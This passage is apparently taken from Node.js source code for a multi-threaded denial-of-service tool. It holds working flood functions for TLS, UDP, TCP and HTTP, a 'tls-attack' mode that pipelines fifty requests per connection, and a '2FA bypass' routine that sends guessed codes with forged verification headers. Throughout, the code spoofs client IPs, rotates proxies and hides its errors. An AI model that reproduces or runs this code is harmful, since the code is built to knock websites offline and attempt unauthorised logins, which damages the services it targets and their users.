            chalk.yellow(`[TLS] Thread ${threadId} TLS connection established`),
          );
          if (process.send) process.send({ type: "request", threadId });
        }
      });

      socket.setTimeout(2000);
      socket.on("timeout", () => socket.destroy());
      socket.on("error", () => {});

      setTimeout(() => {
        if (!socket.destroyed) socket.destroy();
      }, 3000);
    }
  } catch (err) {}
}

// UPDATED: Bypass 2FA with new logic
async function floodBypass2FA(target, threadId, targetPerThread) {
  for (let i = 0; i < targetPerThread; i++) {
    try {
      const userAgent = randomFrom(userAgents);
      const referer = randomFrom(referers);
      const spoofIP = randomIP();
      const proxy = proxyList.length > 0 ? randomFrom(proxyList) : null;
      const twofaPaths = [
        "/2fa",
        "/auth/2fa",
        "/two-factor",
        "/verify-2fa",
        "/bypass-2fa",
      ];
      const path = randomFrom(twofaPaths) + randomQuery();

      const headers = {
        "User-Agent": userAgent,
        Accept:
          "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Encoding": "gzip, deflate",
        "Accept-Language": "en-US,en;q=0.9",
        Referer: referer,
        Cookie: `2fa_bypass=${generate2FACookie()}; session=${crypto.randomBytes(16).toString("hex")}`,
        "X-2FA-Token": crypto.randomBytes(32).toString("hex"),
        "X-2FA-Verified": "true",
        "X-Forwarded-For": spoofIP,
        "CF-Connecting-IP": spoofIP,
        "X-Real-IP": spoofIP,
        Host: new URL(target).hostname,
        ...generateAuthHeaders(),
      };

      let options = {
        headers,
        timeout: 7000,
        httpAgent: keepAliveAgentHttp,
        httpsAgent: keepAliveAgentHttps,
        method: "POST",
        maxRedirects: 5,
        validateStatus: () => true,
      };

      if (proxy) {
        try {
          const agent = new HttpsProxyAgent(proxy);
          options.httpAgent = agent;
          options.httpsAgent = agent;
        } catch {}
      }

      const url = target + path;

      const postData = {
        code: Math.floor(100000 + Math.random() * 900000).toString(),
        remember: true,
        trust_device: true,
        bypass: true,
      };

      const res = await axios.post(url, postData, options);

      if (process.send) process.send({ type: "request", threadId });
      console.log(
        chalk.blue(
          `[2FA] Thread ${threadId} bypass attempt sent - Response [${res.status}]`,
        ),
      );
    } catch (err) {
      if (process.send) process.send({ type: "request", threadId });
      console.log(
        chalk.blue(
          `[2FA] Thread ${threadId} bypass attempt - Response [${err.response?.status || err.code || "ERR"}]`,
        ),
      );
    }
  }
}

// UPDATED: TLS VIP with new logic structure but maintaining TLS functionality
async function floodTLSVIP(target, threadId, targetPerThread) {
  try {
    const parsed = new URL(target);
    const host = parsed.hostname;
    const port = parsed.port || 443;

    const ciphersList = [
      "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384",
      "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:DHE-RSA-AES128-GCM-SHA256:DHE-RSA-AES256-GCM-SHA384",
      "ECDHE-RSA-AES128-SHA:ECDHE-ECDSA-AES128-SHA:ECDHE-RSA-AES256-SHA:ECDHE-ECDSA-AES256-SHA",
    ];

    for (let i = 0; i < targetPerThread; i++) {
      for (let j = 0; j < 10; j++) {
        try {
          const tlsOptions = {
            host: host,
            port: port,
            rejectUnauthorized: false,
            servername: host,
            ciphers: randomFrom(ciphersList),
            secureProtocol: "TLSv1_2_method",
            secureOptions:
              crypto.constants.SSL_OP_NO_SSLv2 |
              crypto.constants.SSL_OP_NO_SSLv3 |
              crypto.constants.SSL_OP_NO_TLSv1 |
              crypto.constants.SSL_OP_NO_TLSv1_1,
            honorCipherOrder: true,
            sessionIdContext: crypto.randomBytes(16).toString("hex"),
          };

          const socket = tls.connect(port, host, tlsOptions, () => {
            if (socket.authorized || !socket.authorizationError) {
              for (let k = 0; k < 5; k++) {
                const request = `GET ${randomPath()}${randomQuery()} HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: ${randomFrom(userAgents)}\r\nX-Forwarded-For: ${randomIP()}\r\nConnection: keep-alive\r\n\r\n`;
                socket.write(request);
              }
              console.log(
                chalk.red(`[TLS-VIP] Thread ${threadId} VIP TLS connection`),
              );
              if (process.send) process.send({ type: "request", threadId });
            }
          });

          socket.setTimeout(3000);
          socket.on("timeout", () => socket.destroy());
          socket.on("error", () => {});

          setTimeout(() => {
            if (!socket.destroyed) socket.destroy();
          }, 4000);
        } catch (err) {}
      }
    }
  } catch (err) {}
}

// UPDATED: TLS Advanced with new logic structure but maintaining TLS functionality
async function floodTLSAdvanced(target, threadId, targetPerThread) {
  try {
    const parsed = new URL(target);
    const host = parsed.hostname;
    const port = parsed.port || 443;

    const tlsVersions = ["TLSv1_2_method", "TLSv1_3_method", "TLS_method"];
    const ecdhCurves = ["P-256", "P-384", "P-521", "X25519"];

    for (let i = 0; i < targetPerThread; i++) {
      for (let attackLoop = 0; attackLoop < 20; attackLoop++) {
        try {
          const tlsOptions = {
            host: host,
            port: port,
            rejectUnauthorized: false,
            servername: host,
            ciphers:
              "ALL:!aNULL:!eNULL:!LOW:!EXP:!RC4:!MD5:!PSK:!SRP:!DSS:!ADH:!DH:!EDH-DSS-DES-CBC3-SHA:!EDH-RSA-DES-CBC3-SHA:!KRB5-DES-CBC3-SHA",
            secureProtocol: randomFrom(tlsVersions),
            secureOptions:
              crypto.constants.SSL_OP_NO_SSLv2 |
              crypto.constants.SSL_OP_NO_SSLv3,
            ecdhCurve: randomFrom(ecdhCurves),
            sessionTimeout: 1,
            maxVersion: "TLSv1.3",
            minVersion: "TLSv1.2",
          };

          const socket = tls.connect(port, host, tlsOptions, () => {
            if (socket.authorized || !socket.authorizationError) {
              const requests = [];
              for (let r = 0; r < 50; r++) {
                requests.push(
                  `GET ${randomPath()}${randomQuery()} HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: ${randomFrom(userAgents)}\r\nX-Forwarded-For: ${randomIP()}\r\nConnection: keep-alive\r\n\r\n`,
                );
              }
              socket.write(requests.join(""));
              console.log(
                chalk.magenta(
                  `[TLS-ADV] Thread ${threadId} Advanced TLS attack`,
                ),
              );
              if (process.send) process.send({ type: "request", threadId });
            }
          });

          socket.setTimeout(1000);
          socket.on("timeout", () => socket.destroy());
          socket.on("error", () => {});

          setTimeout(() => {
            if (!socket.destroyed) socket.destroy();
          }, 2000);
        } catch (err) {}
      }
    }
  } catch (err) {}
}

function threadFlood(target, method, targetPerThread, threadId, duration) {
  const attackMethod = method || "flood-high";
  const endTime = Date.now() + duration * 1000;

  function runAttack() {
    if (Date.now() >= endTime) {
      process.exit(0);
    }

    switch (attackMethod) {
      case "flood-http":
        floodHTTP(target, threadId, targetPerThread);
        break;
      case "flood-udp":
        floodUDP(target, threadId, targetPerThread);
        break;
      case "flood-tcp":
        floodTCP(target, threadId, targetPerThread);
        break;
      case "flood-tls":
        floodTLS(target, threadId, targetPerThread);
        break;
      case "bypass-2fa":
        floodBypass2FA(target, threadId, targetPerThread);
        break;
      case "flood-high":
        // Keep UDP and TCP, update others with new logic
        floodHTTP(target, threadId, Math.floor(targetPerThread / 5));
        floodUDP(target, threadId, Math.floor(targetPerThread / 5));
        floodTCP(target, threadId, Math.floor(targetPerThread / 5));
        floodBypass2FA(target, threadId, Math.floor(targetPerThread / 5));
        floodTLS(target, threadId, Math.floor(targetPerThread / 5));
        break;
      case "tls-vip":
        floodTLSVIP(target, threadId, targetPerThread);
        break;
      case "tls-attack":
        floodTLSAdvanced(target, threadId, targetPerThread);
        break;
    }

    setImmediate(runAttack);
  }

  runAttack();
}

if (process.argv.length > 2 && process.argv[2] === "thread") {
  const target = process.argv[3];
  const method = process.argv[4];
  const targetPerThread = parseInt(process.argv[5]) || 1000;
  const threadId =
    parseInt(process.argv[6]) || Math.floor(Math.random() * 1000);
  const duration = parseInt(process.argv[7]) || 60;

  threadFlood(target, method, targetPerThread, threadId, duration);
} else {
  rl = readline.createInterface({
    input: process.stdin,
    output: process.stdout,
  });
  loadProxiesFromSources();
}
